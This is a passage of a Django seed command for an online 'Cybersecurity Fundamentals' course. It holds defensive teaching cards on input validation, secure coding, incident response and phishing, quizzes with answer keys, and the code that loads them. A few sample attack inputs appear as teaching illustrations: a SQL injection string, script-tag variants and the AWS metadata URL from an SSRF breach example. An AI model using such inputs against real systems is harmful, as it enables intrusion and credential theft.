            "explanation": "**Input Validation (Defense #1)**:\n- **Whitelist, don't blacklist**: Allow only known-good characters. For a username: [a-zA-Z0-9_] only. Blacklisting '<script>' fails because attackers use '<SCRIPT>', '%3Cscript%3E', etc.\n- **Type checking**: If expecting an integer, validate it's an integer (not '5; DROP TABLE users')\n- **Length limits**: Prevent buffer overflows and DoS\n- **Format validation**: Email must match email regex, date must be valid date\n\n**Where to validate**: Server-side (never trust client). Client-side validation is UX, not security.\n\n**Output Encoding (Defense #2)**:\nEven if malicious input gets stored, encode it when displaying:\n- HTML context: `<` → `&lt;`, `>` → `&gt;`, `&` → `&amp;`\n- JavaScript context: Use JSON.stringify, escape backslashes and quotes\n- SQL context: Use parameterized queries (never manually escape)\n- URL context: URL encoding (%20 for space, %3C for <)\n\n**Context matters**: `<div>user_input</div>` needs HTML encoding. `<script>var x = 'user_input'</script>` needs JavaScript encoding. Wrong encoding = vulnerability.\n\n**Defense in depth**: Validate input AND encode output. Validation might fail (regex bug, missed case). Encoding is the last line of defense.",
            "example": "In 2019, Capital One was breached via a Server-Side Request Forgery (SSRF) attack. The web app took a URL as input and fetched it (to display a preview). No validation. Attacker entered: 'http://169.254.169.254/latest/meta-data/iam/security-credentials/' (AWS metadata endpoint). App fetched it, leaked AWS credentials. Attacker used those credentials to access 100 million customer records. Fix: whitelist allowed domains, don't fetch arbitrary URLs.",
            "whyItMatters": "Every input is a potential attack vector: form fields, URL parameters, HTTP headers, cookies, file uploads. If you don't validate and encode, you're vulnerable. It's tedious but non-negotiable.",
        },
        "points": 10,
        "order": 22,
    },
    {
        "card_id": "a3",
        "card_type": "action",
        "title": "Security Audit Checklist",
        "content": "You're auditing a web application before launch. Create a comprehensive security checklist covering authentication, data protection, input handling, and infrastructure. Minimum 15 items across these categories.",
        "details": {
            "timeLimit": "30 minutes",
            "expectedOutput": "A checklist organized by category:\n**Authentication & Sessions**:\n- [ ] ...\n- [ ] ...\n\n**Data Protection**:\n- [ ] ...\n\n**Input Handling**:\n- [ ] ...\n\n**Infrastructure & Config**:\n- [ ] ...\n\nEach item should be specific and testable (not vague like 'check security').",
            "instructorTip": "Think OWASP Top 10. Authentication: MFA, password hashing, session management. Data: HTTPS, encryption at rest, backups. Input: parameterized queries, XSS prevention, file upload validation. Infra: firewall rules, patched dependencies, error logging, no default passwords, rate limiting.",
        },
        "points": 25,
        "order": 23,
    },
    {
        "card_id": "q5",
        "card_type": "quiz",
        "title": "Secure Coding Practices",
        "content": "Which of the following is NOT a secure coding best practice?",
        "details": {
            "options": [
                "Store passwords hashed with bcrypt and a unique salt per user",
                "Validate user input on both client-side and server-side",
                "Display detailed error messages to help users debug authentication failures",
                "Use HTTPS for all pages, not just login/payment pages",
            ],
            "correctAnswer": 2,
            "explanation": "Option C is incorrect (and therefore the answer). Detailed error messages leak information to attackers. 'Invalid username' vs 'Invalid password' tells the attacker which half of the credentials is correct (username enumeration). 'SQL syntax error on line 47' reveals your database structure. Proper error messages: generic to users ('Login failed'), detailed in server logs (for debugging). The other options are all correct best practices.",
        },
        "points": 15,
        "order": 24,
    },
    {
        "card_id": "k16",
        "card_type": "knowledge",
        "title": "Incident Response — The 6 Phases",
        "content": "A breach will happen. The question is: are you prepared to respond? Incident response is a structured process that minimizes damage, restores operations, and prevents recurrence. Organizations without an IR plan take 50% longer to contain breaches (IBM).",
        "details": {
            "explanation": "**The 6 Phases (NIST Framework)**:\n\n**1. Preparation**: Before the breach. Build your IR team, define roles, create runbooks, set up monitoring/logging, practice with simulations. Preparation determines how fast you respond.\n\n**2. Identification**: Detect and validate the incident. Is this a real breach or a false alarm? Gather evidence (logs, network captures, affected systems). Determine scope: what systems are compromised?\n\n**3. Containment**: Stop the bleeding. Short-term: isolate affected systems (network segmentation, disable accounts). Long-term: patch vulnerabilities, remove attacker's access. Goal: prevent spread while preserving evidence.\n\n**4. Eradication**: Remove the threat. Delete malware, close backdoors, fix exploited vulnerabilities. Verify no persistence mechanisms remain (rootkits, scheduled tasks, compromised accounts).\n\n**5. Recovery**: Restore operations. Rebuild compromised systems from clean backups, monitor for reinfection, gradually bring systems online. Validate that everything works and threat is gone.\n\n**6. Lessons Learned (Post-Incident Review)**: What happened? What worked? What failed? How do we prevent this? Update IR plan, patch processes, train staff. This phase is often skipped but most valuable.\n\n**Key metrics**: Time to detect (mean = 207 days, Verizon DBIR), time to contain (mean = 73 days). Faster response = less damage.",
            "example": "NotPetya ransomware (2017) caused $10B in damage globally. Companies with IR plans (Maersk) recovered in weeks by restoring from backups. Companies without (FedEx) lost hundreds of millions and took months to recover. Maersk's IR plan: offline backups, tested restoration procedures, dedicated IR team. FedEx's mistake: no plan, backups were also encrypted, no clear leadership.",
            "whyItMatters": "Responding to a breach without a plan is chaos. Who has authority to shut down systems? How do you preserve evidence? Who communicates with customers/regulators? Panicking and deleting logs (destroying evidence) or ignoring breaches (letting them spread) turns a small incident into a catastrophe.",
        },
        "points": 10,
        "order": 25,
    },
    {
        "card_id": "a4",
        "card_type": "action",
        "title": "Incident Response Plan",
        "content": "Your company's database containing 500,000 customer records (names, emails, hashed passwords) has been exfiltrated. You discovered this when a security researcher contacted you with a sample of the data. Write an incident response plan covering the next 72 hours.",
        "details": {
            "timeLimit": "30 minutes",
            "expectedOutput": "A timeline-based IR plan:\n**Hour 0-2 (Immediate)**:\n- Actions...\n- Who is responsible...\n\n**Hour 2-24**:\n- ...\n\n**Hour 24-72**:\n- ...\n\nInclude: containment actions, evidence preservation, customer notification, legal/regulatory requirements, technical remediation, communication strategy.",
            "instructorTip": "Think: isolate compromised systems, preserve logs, assemble IR team, investigate scope (how was data accessed?), notify legal team (GDPR requires notification within 72 hours), force password resets, notify affected customers, prepare public statement, patch vulnerability, implement additional monitoring, conduct post-mortem.",
        },
        "points": 25,
        "order": 26,
    },
    {
        "card_id": "q6",
        "card_type": "quiz",
        "title": "Incident Response Phases",
        "content": "Your monitoring system detects unusual database queries at 2 AM. You investigate and confirm: an attacker is actively exfiltrating customer data. What is the FIRST action you should take?",
        "details": {
            "options": [
                "Immediately shut down the entire database to stop the exfiltration",
                "Document the attack by taking screenshots and saving logs",
                "Change all passwords and revoke the attacker's access",
                "Isolate the affected systems from the network while preserving evidence",
            ],
            "correctAnswer": 3,
            "explanation": "Isolate the affected systems (D) — this is the Containment phase. You need to stop the attacker's access while preserving evidence (logs, network traffic, memory dumps) for investigation and potential prosecution. Option A (shut down database) destroys evidence in RAM and might be too aggressive (takes down legitimate users). Option B (document) is important but secondary — stop the attack first. Option C (change passwords) is part of containment but incomplete. The order is: contain → preserve evidence → eradicate → recover. In an active breach, every second counts.",
        },
        "points": 15,
        "order": 27,
    },
    {
        "card_id": "d2",
        "card_type": "discussion",
        "title": "The Biggest Cybersecurity Threat",
        "content": "What do you think is the biggest cybersecurity threat in the next 5 years? Ransomware? State-sponsored attacks? AI-powered attacks? Supply chain compromises? Insider threats? Make your case and defend it.",
        "details": {
            "discussionGoal": "Analyzing future threats forces you to think strategically about where to invest security resources. Trends emerge from collective intelligence — hearing diverse perspectives reveals blind spots in your own threat model.",
            "followUp": "Based on this threat, what specific security investment would you prioritize? More training? Better monitoring? Incident response planning? Zero-trust architecture? Why?",
        },
        "points": 15,
        "order": 28,
    },
    {
        "card_id": "q7",
        "card_type": "quiz",
        "title": "Network Security Concepts",
        "content": "A DMZ (Demilitarized Zone) in network security is best described as:",
        "details": {
            "options": [
                "A network segment where all traffic is unencrypted for easier monitoring",
                "A buffer zone between the external network and internal network, containing public-facing servers",
                "A firewall rule that blocks all traffic from untrusted sources",
                "A backup network that activates when the primary network fails",
            ],
            "correctAnswer": 1,
            "explanation": "A DMZ (B) is a network segment between external and internal networks. Public-facing servers (web, email) sit in the DMZ. If they're compromised, attackers still can't directly reach internal systems (protected by another firewall). It's called 'demilitarized' because it's not fully trusted (external) or fully protected (internal) — it's the buffer zone. Not related to encryption (A), not a firewall rule (C), not a backup network (D).",
        },
        "points": 15,
        "order": 29,
    },
    {
        "card_id": "a5",
        "card_type": "action",
        "title": "Personal Security Checklist",
        "content": "Create your own personal cybersecurity action plan. Audit your current security posture and create a checklist of actions to take this week to improve it. Be specific and honest about what you're NOT doing yet.",
        "details": {
            "timeLimit": "20 minutes",
            "expectedOutput": "Two sections:\n\n**Current State** (what I'm doing well / poorly):\n- ✅ ...\n- ❌ ...\n\n**Action Plan** (specific tasks for this week):\n- [ ] Set up password manager (LastPass/Bitwarden), migrate 20 most important accounts\n- [ ] Enable MFA on: email, banking, social media\n- [ ] ...",
            "instructorTip": "Common actions: password manager, unique passwords per site, MFA everywhere, OS/software updates enabled, encrypted backups (3-2-1 rule), VPN for public WiFi, review app permissions, lock screen timeout, full-disk encryption, antivirus enabled.",
        },
        "points": 20,
        "order": 30,
    },
    {
        "card_id": "q8",
        "card_type": "quiz",
        "title": "Comprehensive Security Quiz",
        "content": "A user clicks a malicious link in an email. The link takes them to a fake login page that looks identical to their company's real login. They enter their credentials, which are sent to the attacker. What type of attack is this?",
        "details": {
            "options": [
                "SQL Injection — attacker is injecting malicious SQL",
                "Phishing — attacker is tricking user into revealing credentials",
                "Man-in-the-Middle — attacker is intercepting traffic",
                "Cross-Site Request Forgery — attacker is forging requests",
            ],
            "correctAnswer": 1,
            "explanation": "Phishing (B). The attacker is using social engineering (fake email + fake login page) to trick the user into voluntarily giving up credentials. This isn't SQL Injection (no database involved), MITM (attacker isn't intercepting traffic between user and real server — user is directly connecting to fake server), or CSRF (user isn't authenticated, and the fake page isn't forging requests to the real site). Phishing is the #1 initial attack vector in breaches.",
        },
        "points": 15,
        "order": 31,
    },
    {
        "card_id": "p1",
        "card_type": "power",
        "title": "Security Audit Challenge",
        "content": "Play this card to challenge the group: post a web app URL (or code repo) and invite others to find security vulnerabilities. Set a bounty (XP, reputation) for each valid finding. You must acknowledge and fix (or dispute with evidence) every report.",
        "details": {
            "usageRule": "Post your target (live app or code on GitHub). Others have 1 week to submit vulnerability reports with: description, steps to reproduce, impact assessment, suggested fix. You respond to each within 48 hours: 'Valid — will fix', 'Invalid — here's why', or 'Known limitation — documented'.",
            "learningEffect": "Defending your own code teaches you to think like an attacker. Receiving critiques exposes blind spots. Attacking others' code builds offensive security skills. This mimics real-world bug bounty programs — a critical skill for security professionals.",
        },
        "points": 0,
        "order": 32,
    },
]


class Command(BaseCommand):
    help = "Seed: Cybersecurity Fundamentals"

    def add_arguments(self, parser):
        parser.add_argument("--dry-run", action="store_true")

    def handle(self, *args, **options):
        from api.courses.publish_guard import allow_ungated_publish

        with allow_ungated_publish():  # staff-only seed: curated courses are created as published
            return self._handle_seed(*args, **options)

    def _handle_seed(self, *args, **options):
        dry_run = options["dry_run"]
        instructor = (
            User.objects.filter(is_superuser=True).first() or User.objects.first()
        )
        if not instructor:
            self.stderr.write("No users found.")
            return

        slug = COURSE["slug"]
        if Course.objects.filter(slug=slug).exists():
            self.stdout.write(self.style.WARNING(f"Already exists: {COURSE['title']}"))
            return

        cat_slug = COURSE.pop("category_slug")
        category = (
            CourseCategory.objects.filter(slug=cat_slug).first()
            or CourseCategory.objects.filter(parent__isnull=False).first()
        )

        self.stdout.write(f"Course: {COURSE['title']} | Category: {category}")
        if dry_run:
            COURSE["category_slug"] = cat_slug
            return

        course = Course.objects.create(
            **{k: v for k, v in COURSE.items()},
            category=category,
            instructor=instructor,
            published_at=timezone.now(),
        )
        Card.objects.bulk_create(
            [
                Card(
                    course=course,
                    **{k: v for k, v in c.items() if k != "is_preview"},
                    is_preview=c.get("is_preview", False),
                    is_active=True,
                )
                for c in CARDS
            ]
        )
        course.calculate_totals()
        self._apply_arabic(course)
        COURSE["category_slug"] = cat_slug
        self.stdout.write(
            self.style.SUCCESS(f"Created: {course.title} — {course.total_cards} cards")
        )

    def _apply_arabic(self, course):
        import json
        from pathlib import Path

        ar_file = Path(__file__).parent / "seed_c56_ar.json"
        if not ar_file.exists():
            return 0

        data = json.loads(ar_file.read_text(encoding="utf-8"))
        count = 0

        course_data = data.get("courses", {}).get(course.slug, {})
        for field, value in course_data.items():
            setattr(course, field, value)
            count += 1
        if course_data:
            course.save()

        cards_data = data.get("cards", {}).get(course.slug, {})
        for card_id, card_fields in cards_data.items():
            try:
                card = Card.objects.get(course=course, card_id=card_id)
                for field, value in card_fields.items():
                    setattr(card, field, value)
                    count += 1
                card.save()
            except Card.DoesNotExist:
                pass

        return count
